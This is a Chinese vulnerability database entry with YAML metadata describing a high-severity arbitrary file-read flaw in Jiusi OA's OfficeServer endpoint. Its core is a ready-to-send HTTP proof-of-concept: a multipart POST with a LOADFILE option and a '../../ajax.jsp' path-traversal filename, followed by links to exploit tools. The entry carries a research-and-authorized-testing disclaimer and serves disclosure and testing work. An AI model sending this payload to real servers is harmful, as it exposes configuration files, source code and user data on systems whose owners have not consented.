---
title: 九思OA OfficeServer 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 九思
product: 九思OA
published: '2024-09-09'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c74c5e2e-c1ef-4a29-a008-8da1eeedb89a
biupoc_url: https://poc.biu.life/ti/-eU7q9Z9YkwGiFXfNrOrRkWgLLD7xSlr6diLpbMmZfD1B7C2Iyk2NXQbEv-DVZ9EifjJgH1wapEF014PqYEUTPW6GA
references:
- https://blog.csdn.net/idhalashao/article/details/143893436
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E6%8E%A5%E5%8F%A3dl.jsp%E4%BB%BB%E6%84%8D%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1856621756834168834
- https://github.com/szjr123/JiusiOAExploitTool
- https://www.sxxdckj.com/cms/a/bei-jing-jiu-si-xie-tong-ruan-jian-you-xian-gong-si-OA-xie-tong-ban-gong-xi-tong-cun-zai-ren-yi-wen-jian-du-qu-lou-dong.html
- https://blog.csdn.net/m0_46381222/article/details/143961484
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 九思OA OfficeServer 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-eU7q9Z9YkwGiFXfNrOrRkWgLLD7xSlr6diLpbMmZfD1B7C2Iyk2NXQbEv-DVZ9EifjJgH1wapEF014PqYEUTPW6GA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：九思OA
- **收录日期**：2024-09-09
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /jsoa/OfficeServer?isAjaxDownloadTemplate=false HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 218
Content-Type: multipart/form-data; boundary=------------------------vdildsrhhnsidbwazmoi
Cookie: 
Accept-Encoding: gzip

--------------------------vdildsrhhnsidbwazmoi
Content-Disposition: form-data; name="wswte"

{"OPTION":"LOADFILE","viewDocHistory":"1","FILENAME":"../../ajax.jsp"}
--------------------------vdildsrhhnsidbwazmoi--
```

独立文件：[`pocs/2024/2024_九思oa-officeserver-文件读取漏洞.http`](../../pocs/2024/2024_九思oa-officeserver-文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c74c5e2e-c1ef-4a29-a008-8da1eeedb89a
- https://blog.csdn.net/idhalashao/article/details/143893436
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E6%8E%A5%E5%8F%A3dl.jsp%E4%BB%BB%E6%84%8D%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1856621756834168834
- https://github.com/szjr123/JiusiOAExploitTool
- https://www.sxxdckj.com/cms/a/bei-jing-jiu-si-xie-tong-ruan-jian-you-xian-gong-si-OA-xie-tong-ban-gong-xi-tong-cun-zai-ren-yi-wen-jian-du-qu-lou-dong.html
- https://blog.csdn.net/m0_46381222/article/details/143961484
- https://zhuanlan.zhihu.com/p/1932214870562047555
